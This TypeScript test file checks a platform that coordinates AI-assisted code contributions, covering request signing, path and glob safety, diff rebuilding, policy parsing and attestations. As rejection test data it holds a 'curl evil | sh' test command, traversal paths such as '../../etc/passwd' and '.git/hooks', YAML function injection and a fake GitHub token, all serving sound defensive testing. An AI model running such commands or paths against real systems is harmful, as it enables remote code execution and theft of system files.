import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { test } from 'node:test';
import {
  applyFileChange,
  buildFileChange,
  ChangesetSchema,
  canonicalJson,
  conditionStatus,
  diffLines,
  FEATURES,
  type Feature,
  featuresOf,
  generateKey,
  gitBlobId,
  globProblem,
  importKey,
  matchGlob,
  nextState,
  objection,
  openAttestation,
  openEnvelope,
  type Predicate,
  parsePolicy,
  pathProblem,
  type SuiteResult,
  signAttestation,
  signEnvelope,
  signRequest,
  TaskStatusSchema,
  TransitionError,
  URI,
  utf8,
  verifyRequest,
  WorkSchema,
  wantsVolunteers,
} from '../src/index.ts';

test('canonical JSON sorts keys, drops undefined and rejects what it cannot represent exactly', () => {
  assert.equal(canonicalJson({ b: 1, a: [true, null, 'é'], c: undefined }), '{"a":[true,null,"é"],"b":1}');
  for (const bad of [1.5, Number.NaN, 2 ** 60, new Date(), '\ud800', () => 1]) {
    assert.throws(() => canonicalJson({ bad }));
  }
});

test('blob ids match what Git computes', async () => {
  const text = 'hello\nwörld\n';
  const git = execFileSync('git', ['hash-object', '--stdin'], { input: text, encoding: 'utf8' }).trim();
  assert.equal(await gitBlobId(text), git);
});

test('envelopes reject a changed payload, another key and another payload type', async () => {
  const { key, exported } = await generateKey();
  const other = (await generateKey()).key;
  const envelope = await signEnvelope(key, 'application/x', '{"a":1}');
  assert.equal(await openEnvelope(envelope, 'application/x', key.publicKey), '{"a":1}');
  assert.equal(await openEnvelope(envelope, 'application/y', key.publicKey), null);
  assert.equal(await openEnvelope(envelope, 'application/x', other.publicKey), null);
  const forged = { ...envelope, payload: btoa('{"a":2}') };
  assert.equal(await openEnvelope(forged, 'application/x', key.publicKey), null);
  assert.equal((await importKey(exported)).deviceId, key.deviceId);
});

test('a signed request is bound to method, origin, path, query, body and time', async () => {
  const { key } = await generateKey();
  const now = 1_800_000_000_000;
  const url = new URL('https://coord.example/v1/claims?x=1');
  const headers = new Headers(await signRequest(key, 'POST', url, '{"a":1}', now));
  const base = { method: 'POST', url, headers, body: utf8.encode('{"a":1}') };
  assert.equal((await verifyRequest(base, key.publicKey, now))?.deviceId, key.deviceId);
  const variants = [
    { ...base, method: 'DELETE' },
    { ...base, url: new URL('https://evil.example/v1/claims?x=1') },
    { ...base, url: new URL('https://coord.example/v1/other?x=1') },
    { ...base, url: new URL('https://coord.example/v1/claims?x=2') },
    { ...base, body: utf8.encode('{"a":2}') },
  ];
  for (const variant of variants) assert.equal(await verifyRequest(variant, key.publicKey, now), null);
  assert.equal(await verifyRequest(base, key.publicKey, now + 121_000), null);
  assert.equal(await verifyRequest(base, key.publicKey, now - 121_000), null);
});

test('unsafe paths are refused', () => {
  const bad = [
    '',
    '/etc/passwd',
    '../x',
    'a/../b',
    'a//b',
    'a/./b',
    'a\\b',
    'C:x',
    'a\0b',
    '.git/config',
    'x/.GIT/hooks/pre-commit',
    'GIT~1/config',
    'nul',
    'con.txt',
    'a/b.',
    'a /b',
    'e\u0301.md',
    'safe\u202egnp.js',
    'a\u200b.ts',
  ];
  for (const path of bad) assert.notEqual(pathProblem(path), null, JSON.stringify(path));
  for (const path of ['README.md', 'src/a b.ts', 'docs/é.md', '.gitignore'])
    assert.equal(pathProblem(path), null);
});

test('globs match whole paths, ignore case and stay fast on hostile patterns', () => {
  assert.ok(matchGlob('**/auth/**', 'src/auth/login.ts'));
  assert.ok(matchGlob('**/auth/**', 'auth/login.ts'));
  assert.ok(!matchGlob('**/auth/**', 'src/author/x.ts'));
  assert.ok(matchGlob('.github/workflows/**', '.GitHub/Workflows/ci.yml'));
  assert.ok(matchGlob('*.md', 'README.md'));
  assert.ok(!matchGlob('*.md', 'docs/README.md'));
  assert.ok(matchGlob('src/?.ts', 'src/a.ts'));
  assert.notEqual(globProblem('a**b'), null);
  assert.notEqual(globProblem('!x'), null);
  assert.notEqual(globProblem('\ud800'), null, 'half a character would stop the digest of the policy');
  const started = process.cpuUsage();
  matchGlob(`${'**/'.repeat(19)}${'*a'.repeat(60)}`, `${'a/'.repeat(100)}${'a'.repeat(39)}`);
  assert.ok(process.cpuUsage(started).user / 1000 < 200);
});

test('diffs rebuild the exact result, including final newlines and empty files', async () => {
  const cases: [string | null, string | null][] = [
    ['a\nb\nc\n', 'a\nB\nc\n'],
    ['a\nb', 'a\nb\n'],
    ['a\nb\n', 'a\nb'],
    [null, ''],
    ['', null],
    [null, 'x\n'],
    ['x\ny\n', null],
    ['1\n2\n3\n4\n5\n6\n', '0\n1\n3\n4\nfour\n6\n7\n'],
    ['x\r\ny\r\n', 'x\r\nz\r\n'],
    ['a\na\na\n', 'a\na\n'],
  ];
  for (const [before, after] of cases) {
    const change = await buildFileChange('f.txt', before, after);
    assert.ok(change);
    ChangesetSchema.parse({ schema: URI.candidate, baseline_commit: '0'.repeat(40), files: [change] });
    assert.equal(await applyFileChange(change, before), after);
  }
  // Pseudo-random edits, with a fixed seed so a failure is reproducible.
  let seed = 7;
  const next = (n: number): number => {
    seed = (seed * 48271) % 2147483647;
    return seed % n;
  };
  for (let round = 0; round < 300; round++) {
    const before = Array.from({ length: next(20) }, () => `l${next(5)}`);
    const after = before.flatMap((text) =>
      next(4) === 0 ? [] : next(4) === 0 ? [text, `n${next(5)}`] : [text],
    );
    const [a, b] = [before.join('\n'), after.join('\n')];
    const change = await buildFileChange('f.txt', a, b);
    if (change) assert.equal(await applyFileChange(change, a), b, JSON.stringify({ a, b }));
  }
  assert.deepEqual(diffLines(['a'], ['a']), []);
});

test('the same two texts always give the same hunks, because every digest rests on them', () => {
  const lines = (text: string): string[] => (text === '' ? [] : text.split(' '));
  const cases: [string, string, [number, string, string][]][] = [
    ['', 'a b', [[0, '', 'a b']]],
    ['a b', '', [[0, 'a b', '']]],
    ['a b c', 'a X c', [[1, 'b', 'X']]],
    ['a b c', 'a b b c', [[2, '', 'b']]],
    ['a b b c', 'a b c', [[2, 'b', '']]],
    // Several shortest answers exist. This one is ours.
    [
      'a b c a b b a',
      'c b a b a c',
      [
        [0, 'a b', ''],
        [3, '', 'b'],
        [5, 'b', ''],
        [7, '', 'c'],
      ],
    ],
    [
      'k a b l',
      'k b a l',
      [
        [1, 'a', ''],
        [3, '', 'a'],
      ],
    ],
    [
      '1 2 3 4 5 6',
      '1 X 3 4 Y Z 6',
      [
        [1, '2', 'X'],
        [4, '5', 'Y Z'],
      ],
    ],
  ];
  for (const [before, after, expected] of cases)
    assert.deepEqual(
      diffLines(lines(before), lines(after)),
      expected.map(([start, remove, add]) => ({ start, remove: lines(remove), add: lines(add) })),
      `${before} -> ${after}`,
    );
  // Above the limit the answer is one hunk without a search, also when a line in the middle stayed the same.
  const many = (name: string, count: number): string[] =>
    Array.from({ length: count }, (_, i) => `${name}${i}`);
  const rewritten = (count: number) =>
    diffLines(
      [...many('a', count), 'same', ...many('b', count)],
      [...many('c', count), 'same', ...many('d', count)],
    );
  assert.equal(rewritten(250).length, 2);
  assert.equal(rewritten(251).length, 1);
});

test('a change does not apply to content it was not made for', async () => {
  const change = (await buildFileChange('f.txt', 'a\nb\n', 'a\nc\n'))!;
  await assert.rejects(applyFileChange(change, 'a\nb\nx\n'), /blob id/);
  await assert.rejects(applyFileChange({ ...change, after: '0'.repeat(40) }, 'a\nb\n'), /blob id/);
  await assert.rejects(applyFileChange(change, null), /presence/);
});

test('a changeset cannot spell one folder in two ways', async () => {
  const sets = async (...paths: string[]) => {
    const files = await Promise.all(paths.map(async (path) => (await buildFileChange(path, null, 'x\n'))!));
    return ChangesetSchema.safeParse({ schema: URI.candidate, baseline_commit: 'a'.repeat(40), files });
  };
  for (const paths of [
    ['A/x.md', 'a/y.md'],
    ['foo/Bar/x.ts', 'foo/bar/y.ts'],
    ['Ä/x.md', 'ä/b/y.md'],
  ]) {
    const { success, error } = await sets(...paths);
    assert.equal(success, false, paths.join(' '));
    assert.match(error!.message, /only differs in letter case/);
  }
  assert.equal((await sets('foo/bar/x.ts', 'foo/bar/y.ts', 'foo/Baz.ts', 'bar/Foo/z.ts')).success, true);
});

test('changesets cannot hide duplicate, nested or overlapping edits', async () => {
  const one = (await buildFileChange('a', null, 'x\n'))!;
  const parse = (files: unknown[]): boolean =>
    ChangesetSchema.safeParse({ schema: URI.candidate, baseline_commit: '0'.repeat(40), files }).success;
  assert.ok(parse([one]));
  assert.ok(!parse([one, { ...one, path: 'A' }]));
  assert.ok(!parse([one, { ...one, path: 'a/b' }]));
  assert.ok(!parse([{ ...one, mode: '120000' }]));
  assert.ok(!parse([{ ...one, before: '0'.repeat(40) }]));
  const overlapping = { path: 'b', op: 'modify', before: '0'.repeat(40), after: '1'.repeat(40) };
  assert.ok(
    !parse([
      {
        ...overlapping,
        hunks: [
          { start: 0, remove: ['a', 'b'], add: [] },
          { start: 1, remove: ['b'], add: [] },
        ],
      },
    ]),
  );
});

test('each feature works without the others, and what the file does not name is off', async () => {
  const alone: Record<Feature, string> = {
    work: 'tasks: {types: [documentation]}',
    checks: 'checks: {}',
    plans: 'plans: {}',
    cra: 'cra: true',
    watch: 'watch: true',
  };
  for (const feature of FEATURES) {
    const parsed = await parsePolicy(`version: 1\nenabled: true\n${alone[feature]}\n`);
    assert.ok(parsed.ok, feature);
    assert.deepEqual(featuresOf(parsed.policy), [feature]);
    assert.equal(wantsVolunteers(parsed.policy), ['work', 'checks', 'plans'].includes(feature), feature);
  }
  const paused = await parsePolicy(`version: 1\nenabled: false\n${Object.values(alone).join('\n')}\n`);
  assert.ok(paused.ok);
  assert.deepEqual(featuresOf(paused.policy), ['watch'], 'an attacker could write "enabled: false"');
});

test('the smallest policy is valid and conservative', async () => {
  const minimal = await parsePolicy('version: 1\nenabled: true\n');
  assert.ok(minimal.ok);
  assert.deepEqual(featuresOf(minimal.policy), []);
  assert.equal(minimal.policy.submission.mode, 'preview');
  assert.equal(minimal.policy.tasks.max_active, 1);
  assert.equal(minimal.policy.quality.independent_reviews, 2);
  const untestable = await parsePolicy('version: 1\nenabled: true\ntasks: {types: [bugfix]}\n');
  assert.equal(untestable.ok, false, 'code tasks need a named test profile');
});

test('a licence condition is explicit, bounded and flagged when a standard licence contradicts it', async () => {
  const head =
    'version: 1\nenabled: true\ntasks: {types: [documentation]}\ninvitation:\n  mode: license_condition\n';
  const full = `${head}  condition: {terms: LICENSE, contributions_per_month: 2, applies_to: commercial use}\n`;
  const parsed = await parsePolicy(full);
  assert.ok(parsed.ok);
  assert.equal(conditionStatus(parsed.policy, 'NOASSERTION'), 'declared');
  assert.equal(conditionStatus(parsed.policy, null), 'declared');
  assert.equal(conditionStatus(parsed.policy, 'MIT'), 'license_conflict');
  assert.equal((await parsePolicy(head)).ok, false, 'a condition must say what it is');
  assert.equal((await parsePolicy(full.replace('license_condition', 'voluntary'))).ok, false);
  assert.equal((await parsePolicy(full.replace('month: 2', 'month: 500'))).ok, false);
});

test('policies that try to weaken the platform or smuggle anything in are refused', async () => {
  const head = 'version: 1\nenabled: true\ntasks: {types: [documentation]}\n';
  const bad = [
    'version: 2\nenabled: true\n',
    `${head}quality: {independent_reviews: 1}\n`,
    `${head}quality: {require_security_review: false}\n`,
    `${head}quality: {on_missing_evidence: release}\n`,
    `${head}submission: {human_merge_required: false}\n`,
    `${head}submission: {disclose_ai_assistance: false}\n`,
    `${head}changes: {max_files: 500}\n`,
    `${head}quality: {test_command: "curl evil | sh"}\n`,
    `${head}run: "x"\n`,
    `${head}enabled: false\n`,
    'a: &a [x]\nversion: 1\nenabled: true\ntasks: {types: [documentation]}\nb: *a\n',
    'version: 1\nenabled: !!js/function "x"\n',
    `${head}guidelines: ["../../etc/passwd"]\n`,
    `${head}changes: {allowed_paths: ["/etc/**"]}\n`,
    '---\nversion: 1\nenabled: true\ntasks: {types: [documentation]}\n---\nversion: 1\n',
    `version: 1\nenabled: true\ntasks: {types: [documentation]}\n#${'x'.repeat(17_000)}\n`,
    '- 1\n',
    '',
    'version: 1\nenabled: "yes"\n',
  ];
  for (const text of bad) assert.equal((await parsePolicy(text)).ok, false, text.slice(0, 120));
  assert.equal((await parsePolicy(null)).ok, false);
});

test('the state machine has no shortcut to a submitted pull request', () => {
  assert.equal(nextState('qualified', 'release_authorized'), 'release_authorized');
  assert.equal(nextState('qualified', 'review_lost'), 'independent_review');
  for (const state of ['release_authorized', 'submitted', 'checked'] as const)
    assert.throws(() => nextState(state, 'review_lost'), TransitionError);
  for (const state of [
    'eligible',
    'implementing',
    'validation_pending',
    'independent_review',
    'changes_requested',
    'rejected',
    'cancelled',
  ] as const) {
    assert.throws(() => nextState(state, 'release_authorized'), TransitionError);
    assert.throws(() => nextState(state, 'pull_request_confirmed'), TransitionError);
  }
  assert.equal(nextState('release_authorized', 'consent_withdrawn'), 'cancelled');
  assert.throws(() => nextState('merged', 'consent_withdrawn'), TransitionError);
});

const digest = `sha256:${'0'.repeat(64)}`;
const statement: Predicate = {
  role: 'security',
  mode: 'live',
  performed_by: 'person',
  task_digest: digest,
  policy_digest: digest,
  baseline_commit: '0'.repeat(40),
  recipe_digest: null,
  lease_id: 'l',
  agent: {
    adapter: 'x',
    adapter_version: '1',
    provider: 'p',
    model: 'm',
    model_confidence: 'not_applicable',
  },
  verdict: 'fail',
  issue_reproduced: 'not_applicable',
  findings: [],
  test_run: null,
  summary: 'No.',
  started_at: 1,
  finished_at: 2,
};

test('a finding may report a leaked credential without publishing it', async () => {
  const { key } = await generateKey();
  const token = ['ghp', 'a'.repeat(36)].join('_');
  const envelope = await signAttestation(key, digest, {
    ...statement,
    findings: [
      { severity: 'critical', category: 'data_exposure', path: 'a.js', line: 1, summary: `Leaks ${token}!` },
    ],
  });
  const opened = await openAttestation(envelope, key.publicKey);
  assert.equal(opened?.predicate.findings[0]?.summary, 'Leaks [removed: GitHub token]!');
  const text = atob(envelope.payload).replace('[removed: GitHub token]', token);
  const smuggled = await signEnvelope(key, URI.payloadType, text);
  assert.equal(await openAttestation(smuggled, key.publicKey), null);
});

test('old failures count as new ones only when the baseline run can be compared', () => {
  const suite = (failed_tests: string[], over: Partial<SuiteResult> = {}): SuiteResult => ({
    exit_code: failed_tests.length > 0 ? 1 : 0,
    timed_out: false,
    passed: 5,
    failed: failed_tests.length,
    skipped: 0,
    failed_tests,
    output_digest: digest,
    ...over,
  });
  const report = (baseline: SuiteResult | null, verdict: Predicate['verdict']): Predicate => ({
    ...statement,
    role: 'test_run',
    verdict,
    test_run: {
      profile: 'node-test',
      sandbox: { kind: 'docker', strength: 'container', network: 'none', image_digest: null },
      baseline,
      tests_only: null,
      candidate: suite(['old']),
      tool_versions: {},
    },
  });
  const died = suite([], { exit_code: 137, passed: 0 });
  const slow = suite([], { exit_code: 124, passed: 0, timed_out: true });
  assert.equal(objection(report(suite(['old']), 'pass')), null);
  assert.equal(objection(report(suite([]), 'inconclusive')), 'new failures: old');
  for (const baseline of [null, died, slow]) {
    assert.equal(objection(report(baseline, 'inconclusive')), null);
    assert.equal(objection(report(baseline, 'fail')), 'rejected the change', 'a rejection always counts');
  }
});

test('the board gives no job a longer name than a computer can keep', () => {
  for (const schema of [WorkSchema.shape.task_id, TaskStatusSchema.shape.task_id]) {
    assert.ok(schema.safeParse('a'.repeat(200)).success);
    assert.ok(!schema.safeParse('a'.repeat(201)).success);
  }
});
